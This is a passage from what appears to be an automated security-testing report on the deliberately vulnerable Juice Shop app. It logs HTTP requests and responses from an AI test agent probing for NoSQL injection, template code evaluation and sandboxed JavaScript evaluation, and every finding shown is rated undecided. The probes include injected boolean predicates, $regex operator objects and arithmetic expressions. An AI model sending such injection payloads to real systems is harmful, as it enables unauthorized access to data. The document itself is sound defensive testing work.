HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (true condition, second form) · `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 15: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 15** (false condition, second form) · `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 6: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 2** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/{id}/reviews` as code.
- **Test** — Recorded 11 HTTP responses, including responses to true and false conditions.
- **Result** — the true predicates produced an empty observation; choose a signal present when the condition holds.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the true predicates produced an empty observation; choose a signal present when the condition holds.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/{id}/reviews
Template   1' && {{predicate}} && '1
Responses  baseline 200, 395 B; crafted 200, 30 B

the agent said: "The id path parameter is concatenated unsanitized into a MarsDB $where JS predicate 'this.product == ' + id, allowing injection of arbitrary JS boolean expressions when noSqlCommandChallenge is enabled."

experiment check: the true predicates produced an empty observation; choose a signal present when the condition holds
verdict not accepted: step 2 precedes every plan; cite the controls of declared experiments  (plain: a request made before the test plan cannot be the proof; it must cite the planned experiment's own controls)
verdict not accepted: step 18 is not an answered request; cite only the experiments' requests (steps 6-15)  (plain: a re-read of earlier answers is not a new request; the proof may cite only the requests the test actually sent)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-033-9b5f0f072f2c342b-poc.har`

<a id="t-083"></a>
#### 🟨 T-083 · Review id from request body used — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-16 06:33 UTC | [F-083](../assessment/appsec-assessment-juice-shop-standard.html#t-083) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **9** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-083-4e09a0809d61d32f-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 7** (balanced '$regex') · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrf0232c3717498febc⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Control · step 9** (balanced '$regex') · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrf0232c3717498febc⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Attack · step 6** (syntax break '$regex') · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrf0232c3717498febc⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Attack · step 8** (syntax break '$regex') · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrf0232c3717498febc⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 2** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw"},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 12, where control 'baseline #1' got no answer.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  crafted 400 · 404

the agent said: "id field accepts an object operator selector ($in) that matches the same review as the literal id, proving no type check and operator injection into findOne/update selector"

experiment check: the controls stopped at step 12, where control 'baseline #1' got no answer
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-083-4e09a0809d61d32f-poc.har` · [test details](#details-t-083)

### Code injection

<a id="t-006"></a>
#### 🟨 T-006 · Code injection — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-95 · injection | needs-attention | 2026-12-16 06:34 UTC | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /profile` | account-1 | 302, 30 bytes |
| **6** | `POST /profile` | account-1 | 302, 30 bytes |
| **7** | `POST /profile` | account-1 | 302, 30 bytes |
| **8** | `POST /profile` | account-1 | 302, 30 bytes |
| **9** | `POST /profile` | account-1 | 302, 30 bytes |
| **10** | `POST /profile` | account-1 | 302, 30 bytes |
| **11** | `POST /profile` | account-1 | 302, 30 bytes |
| **12** | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| **19** | `POST /profile` | account-1 | 302, 30 bytes |
| … | 2 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-0f636b45f6f3bd13-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 23** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=vrf3b145577

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 5** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577${
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%24%7B⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 6** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577$
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%24⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 7** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577{{
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%7B%7B⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 8** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577{
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%7B⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 9** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577<%
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%3C%25⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 10** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577<
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%3C⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 11** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577#{
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%23%7B⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 12** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577#
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%23⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 19** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577#{
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%23%7B⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 20** · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf3b145577#
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

username=⟦vrf3b145577%23⟧

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 17 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B; crafted 302

the agent said: "Stored username #{expr} is eval'd server-side on GET /profile, allowing arithmetic code execution via injected expression."

experiment check: the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-006-0f636b45f6f3bd13-poc.har` · [test details](#details-t-006)

<a id="t-029"></a>
#### 🟨 T-029 · Request body evaluated in notevil sandbox — routes/b2bOrder.ts:23 · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-16 06:36 UTC | [F-029](../assessment/appsec-assessment-juice-shop-standard.html#t-029) |

**Why not confirmed:** Prerequisite not met: the target did not show that rceChallenge or rceOccupyChallenge is enabled so the vm.runInContext evaluation branch executes.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 18 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 19 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| … | 11 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-029-b2b8386403ef6413-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 23** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦1⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"cid":"vrfcb4d1b4a","orderNo":"3123a157eea33efdd1b6e000c1464e30","paymentDue":"2026-12-30T06:34:58.477Z"}⟧
```

**Normal request · step 28** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦1⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"cid":"vrfcb4d1b4a","orderNo":"eb33c8621e52adbb0e2fb554d7d5490f","paymentDue":"2026-12-30T06:34:59.477Z"}⟧
```

**Attack · step 24** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 1 of 3 JSON values differ, e.g. /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:58.677Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203*5033⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"3123a157eea33efdd1b6e000c1464e30","paymentDue":"2026-12-30T06:34:58.677Z"}
```

**Attack · step 25** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 1 of 3 JSON values differ, e.g. /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:58.877Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203+5033⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"3123a157eea33efdd1b6e000c1464e30","paymentDue":"2026-12-30T06:34:58.877Z"}
```

**Attack · step 26** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "eb33c8621e52adbb0e2fb554d7d5490f"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:59.077Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203*5034⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"eb33c8621e52adbb0e2fb554d7d5490f","paymentDue":"2026-12-30T06:34:59.077Z"}
```

**Attack · step 27** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "eb33c8621e52adbb0e2fb554d7d5490f"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:59.277Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203+5034⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"eb33c8621e52adbb0e2fb554d7d5490f","paymentDue":"2026-12-30T06:34:59.277Z"}
```

**Attack · step 29** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "eb33c8621e52adbb0e2fb554d7d5490f"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:59.677Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203*5033⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"eb33c8621e52adbb0e2fb554d7d5490f","paymentDue":"2026-12-30T06:34:59.677Z"}
```

**Attack · step 30** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "eb33c8621e52adbb0e2fb554d7d5490f"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:34:59.877Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203+5033⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"eb33c8621e52adbb0e2fb554d7d5490f","paymentDue":"2026-12-30T06:34:59.877Z"}
```

**Attack · step 31** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "34e842f8c86eb0a22b289b9f87864f83"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:35:00.077Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203*5034⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"34e842f8c86eb0a22b289b9f87864f83","paymentDue":"2026-12-30T06:35:00.077Z"}
```

**Attack · step 32** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 23: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "3123a157eea33efdd1b6e000c1464e30" → "34e842f8c86eb0a22b289b9f87864f83"; /paymentDue: "2026-12-30T06:34:58.477Z" → "2026-12-30T06:35:00.277Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfcb4d1b4a","orderLinesData":"⟦7203+5034⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfcb4d1b4a","orderNo":"34e842f8c86eb0a22b289b9f87864f83","paymentDue":"2026-12-30T06:35:00.277Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 26 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Verdict** — 🟡 **Undecided.** Prerequisite not met: the target did not show that rceChallenge or rceOccupyChallenge is enabled so the vm.runInContext evaluation branch executes.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 200 · 200, 106 B

the agent said: "orderLinesData is evaluated server-side by notevil; submitting an arithmetic expression should return its computed result in the response, proving code evaluation rather than inert string storage."

experiment check: fresh arithmetic results were not returned in the controls' answers
verdict not accepted: the engine-error probe has no checked negative form; cite boolean experiments for a negative verdict
verdict not accepted: the engine-error probe has no checked negative form; cite boolean experiments for a negative verdict
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-029-b2b8386403ef6413-poc.har` · [test details](#details-t-029)

#### 🟨 T-029 · Request body evaluated in notevil sandbox — routes/b2bOrder.ts:23 · variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-16 06:37 UTC | [F-029](../assessment/appsec-assessment-juice-shop-standard.html#t-029) |

**Why not confirmed:** No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **7** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **8** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **9** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **10** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **11** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **12** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **13** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **14** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **15** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **16** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **17** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **18** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **19** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| **20** | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| … | 11 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-029-5f4b465d6e54a69e-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 24** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"cid":"vrff205df00","orderNo":"d713936e1c9195dd5c2956c943e4cc5f","paymentDue":"2026-12-30T06:36:39.403Z"}⟧
```

**Normal request · step 29** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"cid":"vrff205df00","orderNo":"0514b0eb47148877177245456e94374b","paymentDue":"2026-12-30T06:36:40.403Z"}⟧
```

**Attack · step 25** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 1 of 3 JSON values differ, e.g. /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:39.603Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348*7586⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"d713936e1c9195dd5c2956c943e4cc5f","paymentDue":"2026-12-30T06:36:39.603Z"}
```

**Attack · step 26** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 1 of 3 JSON values differ, e.g. /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:39.803Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348+7586⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"d713936e1c9195dd5c2956c943e4cc5f","paymentDue":"2026-12-30T06:36:39.803Z"}
```

**Attack · step 27** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "0514b0eb47148877177245456e94374b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:40.003Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348*7587⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"0514b0eb47148877177245456e94374b","paymentDue":"2026-12-30T06:36:40.003Z"}
```

**Attack · step 28** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "0514b0eb47148877177245456e94374b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:40.203Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348+7587⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"0514b0eb47148877177245456e94374b","paymentDue":"2026-12-30T06:36:40.203Z"}
```

**Attack · step 30** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "0514b0eb47148877177245456e94374b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:40.603Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348*7586⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"0514b0eb47148877177245456e94374b","paymentDue":"2026-12-30T06:36:40.603Z"}
```

**Attack · step 31** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
